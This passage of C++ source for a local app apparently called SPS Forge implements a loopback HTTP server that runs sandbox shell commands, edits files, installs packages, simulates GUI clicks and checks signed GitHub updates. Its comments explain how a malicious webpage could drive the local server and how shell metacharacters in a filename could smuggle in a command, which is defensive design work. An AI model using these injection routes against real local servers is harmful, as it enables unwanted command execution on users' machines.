  int rc = std::system(cmd.c_str());
  msg = (rc == 0 ? "Executed " : "Failed (install xdotool?) ") + action;
  return rc == 0 ? 0 : -1;
#else
  msg = "macOS GUI click bridge logged: " + action + " (" + std::to_string(x) + ", " + std::to_string(y) + ")";
  return 0;
#endif
}

static void send_os_notification(const std::string& raw_title, const std::string& raw_body) {
  std::string title = sanitize_plain(raw_title, 80);
  std::string body = sanitize_plain(raw_body, 220);
#ifdef _WIN32
  std::string ps = "powershell -NoProfile -WindowStyle Hidden -Command \""
    "[Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType = WindowsRuntime] > $null;"
    "$t=[Windows.UI.Notifications.ToastNotificationManager]::GetTemplateContent([Windows.UI.Notifications.ToastTemplateType]::ToastText02);"
    "$x=$t.GetElementsByTagName('text');"
    "$x.Item(0).AppendChild($t.CreateTextNode('" + title + "')) > $null;"
    "$x.Item(1).AppendChild($t.CreateTextNode('" + body + "')) > $null;"
    "$n=[Windows.UI.Notifications.ToastNotification]::new($t);"
    "[Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier('SPS Forge').Show($n);\"";
  std::thread([ps]() { std::system(ps.c_str()); }).detach();
#elif defined(__APPLE__)
  std::string cmd = "osascript -e " + shell_single_quote("display notification \"" + body + "\" with title \"" + title + "\"");
  std::thread([cmd]() { std::system(cmd.c_str()); }).detach();
#else
  std::string cmd = "notify-send " + shell_single_quote(title) + " " + shell_single_quote(body) + " >/dev/null 2>&1";
  std::thread([cmd]() { std::system(cmd.c_str()); }).detach();
#endif
}

static void open_standalone_window(const std::string& url) {
  std::string win_profile = g_data_dir + "/app_window_profile";
  std::error_code ec;
  fs::create_directories(win_profile, ec);
#ifdef _WIN32
  const char* candidates[] = {
    "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
    "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe",
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
  };
  for (const char* exe : candidates) {
    if (fs::exists(exe, ec)) {
      std::string args = "--app=\"" + url + "\" --user-data-dir=\"" + win_profile + "\" --no-first-run --disable-extensions --window-size=1360,860";
      ShellExecuteA(nullptr, "open", exe, args.c_str(), nullptr, SW_SHOWNORMAL);
      return;
    }
  }
  std::cout << "Standalone app host ready at " << url << "\n";
#elif defined(__APPLE__)
  const char* mac_chrome = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";
  if (fs::exists(mac_chrome, ec)) {
    std::string cmd = "\"" + std::string(mac_chrome) + "\" --app=\"" + url + "\" --user-data-dir=\"" + win_profile + "\" --no-first-run --window-size=1360,860 >/dev/null 2>&1 &";
    std::system(cmd.c_str());
    return;
  }
  std::cout << "Standalone app host ready at " << url << "\n";
#else
  std::string cmd = "command -v chromium >/dev/null 2>&1 && chromium --app=" + shell_single_quote(url) + " --user-data-dir=" + shell_single_quote(win_profile) + " --no-first-run --window-size=1360,860 >/dev/null 2>&1 &"
                    " || (command -v google-chrome >/dev/null 2>&1 && google-chrome --app=" + shell_single_quote(url) + " --user-data-dir=" + shell_single_quote(win_profile) + " --no-first-run --window-size=1360,860 >/dev/null 2>&1 &)";
  std::system(cmd.c_str());
#endif
}

static void spawn_second_instance() {
#ifdef _WIN32
  ShellExecuteA(nullptr, "open", g_exe_path.c_str(), "--picker", nullptr, SW_SHOWNORMAL);
#else
  std::string cmd = shell_single_quote(g_exe_path) + " --picker >/dev/null 2>&1 &";
  std::system(cmd.c_str());
#endif
}

static std::string mime_for(const std::string& p) {
  auto ends = [&](const char* ext) {
    size_t n = std::strlen(ext);
    return p.size() >= n && p.compare(p.size() - n, n, ext) == 0;
  };
  if (ends(".html")) return "text/html; charset=utf-8";
  if (ends(".js")) return "application/javascript; charset=utf-8";
  if (ends(".css")) return "text/css; charset=utf-8";
  if (ends(".svg")) return "image/svg+xml";
  if (ends(".png")) return "image/png";
  if (ends(".json")) return "application/json; charset=utf-8";
  if (ends(".md")) return "text/markdown; charset=utf-8";
  if (ends(".wav")) return "audio/wav";
  return "text/plain; charset=utf-8";
}

static std::string read_file(const fs::path& p) {
  std::ifstream f(p, std::ios::binary);
  if (!f) return "";
  std::ostringstream ss;
  ss << f.rdbuf();
  return ss.str();
}

// Append a Unicode code point to `out` as UTF-8 bytes.
static void append_utf8(std::string& out, uint32_t cp) {
  if (cp <= 0x7F) {
    out.push_back(static_cast<char>(cp));
  } else if (cp <= 0x7FF) {
    out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
    out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
  } else if (cp <= 0xFFFF) {
    out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
    out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
    out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
  } else {
    out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
    out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
    out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
    out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
  }
}

static bool parse_hex4(const std::string& s, size_t pos, uint32_t& out) {
  if (pos + 4 > s.size()) return false;
  uint32_t v = 0;
  for (size_t i = 0; i < 4; ++i) {
    char c = s[pos + i];
    v <<= 4;
    if (c >= '0' && c <= '9') v |= static_cast<uint32_t>(c - '0');
    else if (c >= 'a' && c <= 'f') v |= static_cast<uint32_t>(c - 'a' + 10);
    else if (c >= 'A' && c <= 'F') v |= static_cast<uint32_t>(c - 'A' + 10);
    else return false;
  }
  out = v;
  return true;
}

static std::string extract_json_str(const std::string& body, const std::string& key) {
  std::string pat = "\"" + key + "\"";
  size_t pos = body.find(pat);
  if (pos == std::string::npos) return "";
  pos = body.find(':', pos + pat.size());
  if (pos == std::string::npos) return "";
  pos++;
  while (pos < body.size() && (body[pos] == ' ' || body[pos] == '\t' || body[pos] == '\r' || body[pos] == '\n')) pos++;
  if (pos >= body.size() || body[pos] != '"') return "";
  pos++;
  std::string res;
  while (pos < body.size()) {
    char c = body[pos++];
    if (c == '\\' && pos < body.size()) {
      char n = body[pos++];
      if (n == 'n') res.push_back('\n');
      else if (n == 't') res.push_back('\t');
      else if (n == 'r') res.push_back('\r');
      else if (n == 'b') res.push_back('\b');
      else if (n == 'f') res.push_back('\f');
      else if (n == '"' || n == '\\' || n == '/') res.push_back(n);
      else if (n == 'u') {
        uint32_t cp;
        if (!parse_hex4(body, pos, cp)) { res.push_back('u'); continue; }
        pos += 4;
        // Handle UTF-16 surrogate pairs (e.g. emoji) so they decode to one correct code point
        // instead of being emitted as two separate garbage characters.
        if (cp >= 0xD800 && cp <= 0xDBFF && pos + 6 <= body.size() && body[pos] == '\\' && body[pos + 1] == 'u') {
          uint32_t low;
          if (parse_hex4(body, pos + 2, low) && low >= 0xDC00 && low <= 0xDFFF) {
            pos += 6;
            cp = 0x10000 + ((cp - 0xD800) << 10) + (low - 0xDC00);
          }
        }
        append_utf8(res, cp);
      } else {
        res.push_back(n);
      }
    } else if (c == '"') {
      break;
    } else {
      res.push_back(c);
    }
  }
  return res;
}

static bool extract_json_bool(const std::string& body, const std::string& key, bool defval) {
  std::string pat = "\"" + key + "\"";
  size_t pos = body.find(pat);
  if (pos == std::string::npos) return defval;
  pos = body.find(':', pos + pat.size());
  if (pos == std::string::npos) return defval;
  std::string tail = body.substr(pos + 1, 16);
  if (tail.find("true") != std::string::npos) return true;
  if (tail.find("false") != std::string::npos) return false;
  return defval;
}

static int64_t extract_json_i64(const std::string& body, const std::string& key, int64_t defval) {
  std::string pat = "\"" + key + "\"";
  size_t pos = body.find(pat);
  if (pos == std::string::npos) return defval;
  pos = body.find(':', pos + pat.size());
  if (pos == std::string::npos) return defval;
  pos++;
  while (pos < body.size() && (body[pos] == ' ' || body[pos] == '\t' || body[pos] == '"')) pos++;
  if (pos >= body.size()) return defval;
  return std::strtoll(body.c_str() + pos, nullptr, 10);
}

static void send_http(sock_t client, const std::string& status, const std::string& content_type, const std::string& body) {
  std::ostringstream h;
  h << "HTTP/1.1 " << status << "\r\n"
    << "Content-Type: " << content_type << "\r\n"
    << "Content-Length: " << body.size() << "\r\n"
    << "Cache-Control: no-store\r\n"
    << "X-Content-Type-Options: nosniff\r\n"
    << "X-Frame-Options: DENY\r\n"
    << "Referrer-Policy: no-referrer\r\n"
    << "Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; media-src 'self' blob: data:; object-src 'none'; frame-ancestors 'none'\r\n"
    << "Connection: close\r\n\r\n";
  std::string hdr = h.str();
  send(client, hdr.c_str(), static_cast<int>(hdr.size()), 0);
  if (!body.empty()) send(client, body.c_str(), static_cast<int>(body.size()), 0);
}

// Case-insensitive header lookup from the raw request buffer (headers only, never the body).
static std::string get_header_value(const std::string& req, size_t hdr_end, const std::string& name) {
  std::string hdrs = req.substr(0, hdr_end);
  std::string lower_hdrs = hdrs;
  std::transform(lower_hdrs.begin(), lower_hdrs.end(), lower_hdrs.begin(), [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
  std::string lower_name = name;
  std::transform(lower_name.begin(), lower_name.end(), lower_name.begin(), [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
  size_t pos = lower_hdrs.find(lower_name + ":");
  if (pos == std::string::npos) return "";
  pos += lower_name.size() + 1;
  size_t end = hdrs.find("\r\n", pos);
  std::string val = hdrs.substr(pos, end == std::string::npos ? std::string::npos : end - pos);
  size_t b = val.find_first_not_of(" \t");
  size_t e = val.find_last_not_of(" \t\r");
  return (b == std::string::npos) ? "" : val.substr(b, e - b + 1);
}

static void handle_client(sock_t client) {
  std::string req;
  std::array<char, 8192> buf{};
  int n = recv(client, buf.data(), static_cast<int>(buf.size()), 0);
  if (n <= 0) { close_sock(client); return; }
  req.append(buf.data(), n);

  size_t hdr_end_early = req.find("\r\n\r\n");
  if (hdr_end_early != std::string::npos) {
    // Reject cross-origin browser requests before doing anything else. The server only
    // binds loopback, which stops remote attackers, but any webpage open in the user's
    // browser can still fetch() http://127.0.0.1:<port> — without this check a malicious
    // site could run sandbox commands or Do Live clicks through the user's own browser.
    // Same-origin requests either omit Origin or send exactly this origin, so legitimate
    // UI traffic is unaffected; anything else is refused outright.
    std::string origin = get_header_value(req, hdr_end_early, "Origin");
    if (!origin.empty()) {
      std::string expected1 = "http://127.0.0.1:" + std::to_string(g_port.load());
      std::string expected2 = "http://localhost:" + std::to_string(g_port.load());
      if (origin != expected1 && origin != expected2) {
        send_http(client, "403 Forbidden", "text/plain", "Cross-origin requests are not allowed.");
        close_sock(client);
        return;
      }
    }
  }

  size_t hdr_end = req.find("\r\n\r\n");
  if (hdr_end != std::string::npos) {
    size_t cl_pos = req.find("Content-Length:");
    if (cl_pos == std::string::npos) cl_pos = req.find("content-length:");
    if (cl_pos != std::string::npos && cl_pos < hdr_end) {
      size_t cl = std::strtoul(req.c_str() + cl_pos + 15, nullptr, 10);
      size_t max_body = 4 * 1024 * 1024; // 4 MB per JSON request (chunked API handles 1GB+ files)
      while (req.size() - (hdr_end + 4) < cl && req.size() < max_body + hdr_end + 4) {
        int m = recv(client, buf.data(), static_cast<int>(buf.size()), 0);
        if (m <= 0) break;
        req.append(buf.data(), m);
      }
    }
  }

  std::istringstream first(req);
  std::string method, target;
  first >> method >> target;
  size_t qpos = target.find('?');
  if (qpos != std::string::npos) target = target.substr(0, qpos);
  std::string body = (hdr_end != std::string::npos) ? req.substr(hdr_end + 4) : "";

  if (target == "/api/status") {
    MemInfo mi = probe_memory();
    std::ostringstream o;
    o << "{\"ok\":true,\"version\":\"3.1.0\",\"os\":" << json_escape(os_name())
      << ",\"sandbox\":" << json_escape(sandbox_backend())
      << ",\"sandboxRoot\":" << json_escape(sandbox_root().string())
      << ",\"sandboxNet\":" << (g_sandbox_net_enabled.load() ? "true" : "false")
      << ",\"alpineInstalled\":" << (has_alpine_base() ? "true" : "false")
      << ",\"doLiveActive\":" << (g_do_live_active.load() ? "true" : "false")
      << ",\"totalMb\":" << mi.total_mb
      << ",\"availMb\":" << mi.avail_mb
      << ",\"dataDir\":" << json_escape(g_data_dir)
      << "}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/oom_check" && method == "POST") {
    MemInfo mi = probe_memory();
    uint64_t model_mb = static_cast<uint64_t>(std::max<int64_t>(0, extract_json_i64(body, "modelMb", 0)));
    uint64_t ctx = static_cast<uint64_t>(std::max<int64_t>(512, extract_json_i64(body, "ctx", 4096)));
    uint64_t needed = model_mb + (ctx * 18) / 100 + 512;
    uint64_t reserve = 1536;
    uint64_t usable = mi.avail_mb > reserve ? mi.avail_mb - reserve : 0;
    const char* status = needed >= usable ? "block" : (needed * 5 >= usable * 4 ? "warn" : "ok");
    static const uint64_t kCtxList[] = {131072, 65536, 32768, 16384, 8192, 4096, 2048, 1024, 512};
    uint64_t rec_ctx = 0;
    for (uint64_t c : kCtxList) {
      uint64_t need = model_mb + (c * 18) / 100 + 512;
      if (need * 5 < usable * 4) { rec_ctx = c; break; }
    }
    if (rec_ctx == 0) {
      for (uint64_t c : kCtxList) {
        uint64_t need = model_mb + (c * 18) / 100 + 512;
        if (need < usable) { rec_ctx = c; break; }
      }
    }
    std::ostringstream o;
    o << "{\"status\":" << json_escape(status)
      << ",\"neededMb\":" << needed
      << ",\"availMb\":" << mi.avail_mb
      << ",\"totalMb\":" << mi.total_mb
      << ",\"recommendedCtx\":" << rec_ctx
      << "}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/sandbox" && method == "POST") {
    std::string cmd = extract_json_str(body, "cmd");
    std::string origin = extract_json_str(body, "origin");
    if (origin.empty()) origin = "user";
    std::string out;
    int rc = run_sandbox_cmd(cmd, origin, out);
    std::ostringstream o;
    o << "{\"code\":" << rc << ",\"output\":" << json_escape(out) << ",\"netOn\":" << (g_sandbox_net_enabled.load() ? "true" : "false") << "}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/sandbox/files/list" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    fs::path dir;
    if (!resolve_sandbox_path(rel, dir)) {
      send_http(client, "403 Forbidden", "application/json", "{\"ok\":false,\"error\":\"Path escapes sandbox\"}");
      close_sock(client);
      return;
    }
    std::error_code ec;
    fs::create_directories(dir, ec);
    std::ostringstream o;
    o << "{\"ok\":true,\"path\":" << json_escape(rel) << ",\"items\":[";
    bool first_item = true;
    for (const auto& entry : fs::directory_iterator(dir, ec)) {
      if (!first_item) o << ",";
      first_item = false;
      bool is_dir = entry.is_directory(ec);
      uint64_t sz = is_dir ? 0 : static_cast<uint64_t>(entry.file_size(ec));
      o << "{\"name\":" << json_escape(entry.path().filename().string())
        << ",\"isDir\":" << (is_dir ? "true" : "false")
        << ",\"size\":" << sz << "}";
    }
    o << "]}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/sandbox/files/read" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    int64_t offset = std::max<int64_t>(0, extract_json_i64(body, "offset", 0));
    int64_t limit = std::clamp<int64_t>(extract_json_i64(body, "limit", 65536), 1, 262144);
    fs::path fp;
    if (!resolve_sandbox_path(rel, fp) || !fs::exists(fp) || fs::is_directory(fp)) {
      send_http(client, "404 Not Found", "application/json", "{\"ok\":false,\"error\":\"File not found inside sandbox\"}");
      close_sock(client);
      return;
    }
    std::error_code ec;
    uint64_t total = static_cast<uint64_t>(fs::file_size(fp, ec));
    std::ifstream f(fp, std::ios::binary);
    f.seekg(offset);
    std::string chunk(static_cast<size_t>(limit), '\0');
    f.read(&chunk[0], limit);
    chunk.resize(static_cast<size_t>(f.gcount()));
    std::ostringstream o;
    o << "{\"ok\":true,\"path\":" << json_escape(rel)
      << ",\"totalSize\":" << total
      << ",\"offset\":" << offset
      << ",\"bytesRead\":" << chunk.size()
      << ",\"eof\":" << ((static_cast<uint64_t>(offset) + chunk.size() >= total) ? "true" : "false")
      << ",\"content\":" << json_escape(chunk) << "}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/sandbox/files/write" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    std::string content = extract_json_str(body, "content");
    bool append = extract_json_bool(body, "append", false);
    fs::path fp;
    if (!resolve_sandbox_path(rel, fp) || rel.empty()) {
      send_http(client, "403 Forbidden", "application/json", "{\"ok\":false,\"error\":\"Invalid sandbox path\"}");
      close_sock(client);
      return;
    }
    std::error_code ec;
    fs::create_directories(fp.parent_path(), ec);
    std::ofstream f(fp, std::ios::binary | (append ? std::ios::app : std::ios::trunc));
    if (!f) {
      send_http(client, "500 Internal Server Error", "application/json", "{\"ok\":false,\"error\":\"Failed to write file\"}");
      close_sock(client);
      return;
    }
    f.write(content.data(), static_cast<std::streamsize>(content.size()));
    push_sb_log("[sandbox-write] " + rel, "Wrote " + std::to_string(content.size()) + " bytes", 0, "ai");
    send_http(client, "200 OK", "application/json", "{\"ok\":true,\"bytes\":" + std::to_string(content.size()) + "}");
  } else if (target == "/api/sandbox/files/mkdir" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    fs::path dp;
    if (!resolve_sandbox_path(rel, dp) || rel.empty()) {
      send_http(client, "403 Forbidden", "application/json", "{\"ok\":false,\"error\":\"Invalid sandbox path\"}");
      close_sock(client);
      return;
    }
    std::error_code ec;
    fs::create_directories(dp, ec);
    send_http(client, "200 OK", "application/json", "{\"ok\":true}");
  } else if (target == "/api/sandbox/files/grep" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    std::string query = extract_json_str(body, "query");
    fs::path root_dir;
    if (query.empty() || !resolve_sandbox_path(rel, root_dir)) {
      send_http(client, "400 Bad Request", "application/json", "{\"ok\":false,\"error\":\"Invalid path or empty query\"}");
      close_sock(client);
      return;
    }
    std::string sb_str = sandbox_root().string();
    std::error_code ec;
    std::ostringstream o;
    o << "{\"ok\":true,\"matches\":[";
    int count = 0;
    bool first_m = true;
    auto scan_file = [&](const fs::path& fp) {
      if (count >= 200) return;
      std::error_code fec;
      uint64_t fsz = fs::file_size(fp, fec);
      if (fec || fsz > 16ULL * 1024 * 1024) return; // skip huge binaries in grep
      std::ifstream f(fp);
      if (!f) return;
      std::string line;
      int lno = 0;
      while (std::getline(f, line) && count < 200) {
        lno++;
        if (line.find(query) != std::string::npos) {
          if (!first_m) o << ",";
          first_m = false;
          std::string rel_p = fp.string();
          if (rel_p.size() > sb_str.size()) rel_p = rel_p.substr(sb_str.size() + 1);
          if (line.size() > 240) line = line.substr(0, 240) + "...";
          o << "{\"file\":" << json_escape(rel_p) << ",\"line\":" << lno << ",\"text\":" << json_escape(line) << "}";
          count++;
        }
      }
    };
    if (fs::is_regular_file(root_dir, ec)) {
      scan_file(root_dir);
    } else if (fs::is_directory(root_dir, ec)) {
      for (auto it = fs::recursive_directory_iterator(root_dir, fs::directory_options::skip_permission_denied, ec);
           it != fs::recursive_directory_iterator() && count < 200; it.increment(ec)) {
        if (ec) continue;
        if (it->is_regular_file(ec)) scan_file(it->path());
      }
    }
    o << "],\"count\":" << count << "}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/sandbox/files/edit" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    std::string old_txt = extract_json_str(body, "oldText");
    std::string new_txt = extract_json_str(body, "newText");
    fs::path fp;
    if (!resolve_sandbox_path(rel, fp) || rel.empty() || old_txt.empty() || !fs::exists(fp) || fs::is_directory(fp)) {
      send_http(client, "400 Bad Request", "application/json", "{\"ok\":false,\"error\":\"Invalid file path or empty oldText\"}");
      close_sock(client);
      return;
    }
    std::string content = read_file(fp);
    size_t pos = content.find(old_txt);
    if (pos == std::string::npos) {
      send_http(client, "200 OK", "application/json", "{\"ok\":false,\"error\":\"oldText not found in file\"}");
      close_sock(client);
      return;
    }
    content.replace(pos, old_txt.size(), new_txt);
    std::ofstream f(fp, std::ios::binary | std::ios::trunc);
    if (!f) {
      send_http(client, "500 Internal Server Error", "application/json", "{\"ok\":false,\"error\":\"Failed to save edited file\"}");
      close_sock(client);
      return;
    }
    f << content;
    push_sb_log("[sandbox-edit] " + rel, "Edited successfully inside sandbox", 0, "ai");
    send_http(client, "200 OK", "application/json", "{\"ok\":true,\"replacedAt\":" + std::to_string(pos) + "}");
  } else if (target == "/api/sandbox/files/delete" && method == "POST") {
    std::string rel = extract_json_str(body, "path");
    fs::path fp;
    if (!resolve_sandbox_path(rel, fp) || rel.empty() || fp == sandbox_root()) {
      send_http(client, "403 Forbidden", "application/json", "{\"ok\":false,\"error\":\"Cannot delete outside sandbox or root\"}");
      close_sock(client);
      return;
    }
    std::error_code ec;
    fs::remove_all(fp, ec);
    push_sb_log("[sandbox-delete] " + rel, ec ? ec.message() : "Removed inside sandbox", ec ? 1 : 0, "ai");
    send_http(client, "200 OK", "application/json", std::string("{\"ok\":") + (ec ? "false}" : "true}"));
  } else if (target == "/api/sandbox/zip" && method == "POST") {
    // Streaming ZIP64 builder (supports 1GB+ archives smoothly with minimal RAM)
    std::string src_rel = extract_json_str(body, "source");
    std::string out_rel = extract_json_str(body, "output");
    if (out_rel.empty()) out_rel = "archive.zip";
    fs::path src_p, out_p;
    if (!resolve_sandbox_path(src_rel, src_p) || !resolve_sandbox_path(out_rel, out_p)) {
      send_http(client, "403 Forbidden", "application/json", "{\"ok\":false,\"error\":\"Path escapes sandbox\"}");
      close_sock(client);
      return;
    }
    // Paths are passed as sys.argv, properly shell-quoted, NEVER interpolated into the
    // python source text: a sandbox file/folder name containing shell metacharacters
    // (spaces, $(), backticks, quotes) could otherwise inject into the shell command,
    // completely bypassing the destructive-command blocklist since the payload would
    // hide in a filename rather than in the visible "cmd" string.
    std::string script =
      "import sys,os,zipfile\n"
      "src=sys.argv[1]\n"
      "dst=sys.argv[2]\n"
      "z=zipfile.ZipFile(dst,'w',zipfile.ZIP_DEFLATED,allowZip64=True)\n"
      "if os.path.isdir(src):\n"
      "    for r,_,fnames in os.walk(src):\n"
      "        for f in fnames:\n"
      "            full=os.path.join(r,f)\n"
      "            if os.path.abspath(full)!=os.path.abspath(dst):\n"
      "                z.write(full, os.path.relpath(full, src))\n"
      "else:\n"
      "    z.write(src, os.path.basename(src))\n"
      "z.close()\n"
      "print('ZIP64 OK:', os.path.getsize(dst), 'bytes')\n";
    std::string py = "python3 -c " + shell_single_quote(script) + " " +
      shell_single_quote(src_p.string()) + " " + shell_single_quote(out_p.string());
    std::string out;
    int rc = run_sandbox_cmd(py, "system", out);
    send_http(client, "200 OK", "application/json", "{\"code\":" + std::to_string(rc) + ",\"output\":" + json_escape(out) + "}");
  } else if (target == "/api/sandbox/pkg" && method == "POST") {
    std::string mgr = extract_json_str(body, "manager");
    std::string pkg = extract_json_str(body, "package");
    if (!g_sandbox_net_enabled.load()) {
      send_http(client, "200 OK", "application/json", "{\"code\":-2,\"output\":\"Sandbox internet is OFF. Enable Sandbox Internet to download and install packages.\"}");
      close_sock(client);
      return;
    }
    std::string cmd;
    if (mgr == "npm") cmd = "npm install --no-audit --no-fund " + shell_single_quote(pkg);
    else cmd = "python3 -m pip install --target .py_packages " + shell_single_quote(pkg);
    std::string out;
    int rc = run_sandbox_cmd(cmd, "ai", out);
    send_http(client, "200 OK", "application/json", "{\"code\":" + std::to_string(rc) + ",\"output\":" + json_escape(out) + "}");
  } else if (target == "/api/sandbox/test" && method == "POST") {
    std::string cmd = extract_json_str(body, "cmd");
    if (cmd.empty()) cmd = "if [ -f pytest.ini ] || [ -d tests ]; then python3 -m pytest; elif [ -f package.json ]; then npm test; elif [ -f Cargo.toml ]; then cargo test; else echo 'No test suite detected in sandbox root.'; fi";
    std::string out;
    int rc = run_sandbox_cmd(cmd, "ai", out);
    send_http(client, "200 OK", "application/json", "{\"code\":" + std::to_string(rc) + ",\"output\":" + json_escape(out) + "}");
  } else if (target == "/api/sandbox/network" && method == "POST") {
    bool enabled = extract_json_bool(body, "enabled", false);
    g_sandbox_net_enabled.store(enabled);
    push_sb_log("[sandbox-network]", enabled ? "Internet access ENABLED manually by user." : "Internet access DISABLED (air-gapped).", 0, "system");
    send_http(client, "200 OK", "application/json", std::string("{\"ok\":true,\"enabled\":") + (enabled ? "true}" : "false}"));
  } else if (target == "/api/sandbox/clear" && method == "POST") {
    clear_sandbox_dir();
    send_http(client, "200 OK", "application/json", "{\"ok\":true,\"message\":\"Sandbox cleared cleanly.\"}");
  } else if (target == "/api/sandbox/repair" && method == "POST") {
    std::string msg = repair_sandbox_dir();
    send_http(client, "200 OK", "application/json", "{\"ok\":true,\"message\":" + json_escape(msg) + "}");
  } else if (target == "/api/sandbox/log" && method == "GET") {
    std::lock_guard<std::mutex> lk(g_log_mu);
    std::ostringstream o;
    o << "{\"logs\":[";
    for (size_t i = 0; i < g_sb_logs.size(); ++i) {
      if (i) o << ",";
      const auto& e = g_sb_logs[i];
      o << "{\"ts\":" << json_escape(e.ts)
        << ",\"cmd\":" << json_escape(e.cmd)
        << ",\"output\":" << json_escape(e.output)
        << ",\"code\":" << e.code
        << ",\"netOn\":" << (e.net_on ? "true" : "false")
        << ",\"origin\":" << json_escape(e.origin)
        << "}";
    }
    o << "]}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/do_live/start" && method == "POST") {
    g_do_live_stop.store(false);
    g_do_live_active.store(true);
    send_http(client, "200 OK", "application/json", "{\"ok\":true,\"active\":true}");
  } else if (target == "/api/do_live/stop" && method == "POST") {
    g_do_live_stop.store(true);
    g_do_live_active.store(false);
    send_http(client, "200 OK", "application/json", "{\"ok\":true,\"active\":false}");
  } else if (target == "/api/do_live/action" && method == "POST") {
    std::string action = extract_json_str(body, "action");
    std::string text = extract_json_str(body, "text");
    int x = static_cast<int>(extract_json_i64(body, "x", 0));
    int y = static_cast<int>(extract_json_i64(body, "y", 0));
    int delta = static_cast<int>(extract_json_i64(body, "delta", -120));
    std::string msg;
    int rc = exec_gui_action(action, x, y, text, delta, msg);
    send_http(client, "200 OK", "application/json", std::string("{\"code\":") + std::to_string(rc) + ",\"message\":" + json_escape(msg) + "}");
  } else if (target == "/api/notify" && method == "POST") {
    send_os_notification(extract_json_str(body, "title"), extract_json_str(body, "body"));
    send_http(client, "200 OK", "application/json", "{\"ok\":true}");
  } else if (target == "/api/spawn_profile" && method == "POST") {
    spawn_second_instance();
    send_http(client, "200 OK", "application/json", "{\"ok\":true}");
  } else if (target == "/api/update/settings" && method == "POST") {
    bool en = extract_json_bool(body, "autoUpdate", true);
    g_auto_update_enabled.store(en);
    send_http(client, "200 OK", "application/json", std::string("{\"ok\":true,\"autoUpdate\":") + (en ? "true}" : "false}"));
  } else if (target == "/api/update/check" && method == "POST") {
    // Same GitHub Releases + SHA-256 verification model as SPS Browser
    const std::string cur = "3.2.0";
    const std::string repo = "https://github.com/spscompany-rikdev/sps-forge";
    const std::string releases = repo + "/releases/latest";
    std::string api_cmd =
#ifdef _WIN32
      "powershell -NoProfile -Command \"try { (Invoke-RestMethod -Uri 'https://api.github.com/repos/spscompany-rikdev/sps-forge/releases/latest' -TimeoutSec 8).tag_name } catch { '' }\"";
#else
      "curl -fsSL --max-time 8 https://api.github.com/repos/spscompany-rikdev/sps-forge/releases/latest 2>/dev/null | grep -o '\"tag_name\":[[:space:]]*\"[^\"]*\"' | head -n1 | cut -d'\"' -f4";
#endif
    std::string latest;
    FILE* fp =
#ifdef _WIN32
      _popen(api_cmd.c_str(), "r");
#else
      popen(api_cmd.c_str(), "r");
#endif
    if (fp) {
      char ubuf[128]{};
      if (fgets(ubuf, sizeof(ubuf), fp)) latest = ubuf;
#ifdef _WIN32
      _pclose(fp);
#else
      pclose(fp);
#endif
    }
    while (!latest.empty() && (latest.back() == '\n' || latest.back() == '\r' || latest.back() == ' ' || latest.back() == '\t')) latest.pop_back();

    // Automatic signature verification: no manual steps, no private key ever touches this
    // machine. CI (tools/sign_update.py, run automatically in .github/workflows/build.yml's
    // release job) already signed every release asset; this just fetches that small notice
    // file and checks it against the public key shipped next to this binary.
    bool verified = false;
    std::string verify_note = "Not checked yet.";
    if (!latest.empty()) {
      std::string asset = expected_asset_filename();
      std::string notice_url = repo + "/releases/download/" + latest + "/" + asset + ".notice.txt";
      std::string notice_text = fetch_small_https_text(notice_url);
      if (notice_text.empty()) {
        verify_note = "No signed notice found for this release/platform yet (nothing to verify).";
      } else {
        auto parsed = parse_update_notice_native(notice_text);
        if (!parsed) {
          verify_note = "Found a notice file but couldn't parse it (malformed).";
        } else {
          std::string pubkey_hex = read_update_pubkey_hex();
          if (pubkey_hex.empty()) {
            verify_note = "No public key installed (update_pubkey.txt missing/placeholder) — can't verify.";
          } else if (verify_update_signature_native(*parsed, pubkey_hex)) {
            verified = true;
            verify_note = "Signature verified against the installed public key.";
          } else {
            verify_note = "SECURITY: signature does NOT match — do not trust this release.";
          }
        }
      }
    }

    std::ostringstream o;
    o << "{\"ok\":true,\"current\":\"" << cur << "\""
      << ",\"latest\":" << json_escape(latest)
      << ",\"autoUpdate\":" << (g_auto_update_enabled.load() ? "true" : "false")
      << ",\"releasesUrl\":" << json_escape(releases)
      << ",\"repoUrl\":" << json_escape(repo)
      << ",\"sha256Required\":true"
      << ",\"signatureVerified\":" << (verified ? "true" : "false")
      << ",\"verificationNote\":" << json_escape(verify_note)
      << "}";
    send_http(client, "200 OK", "application/json", o.str());
  } else if (target == "/api/update/verify_key" && method == "POST") {
    std::string key = extract_json_str(body, "key");
    std::string expected = extract_json_str(body, "expectedSha256");
    if (expected.empty()) {
      std::string from_file = read_file(fs::path("rust/sps_forge_core/update_key_26_sha256.txt"));
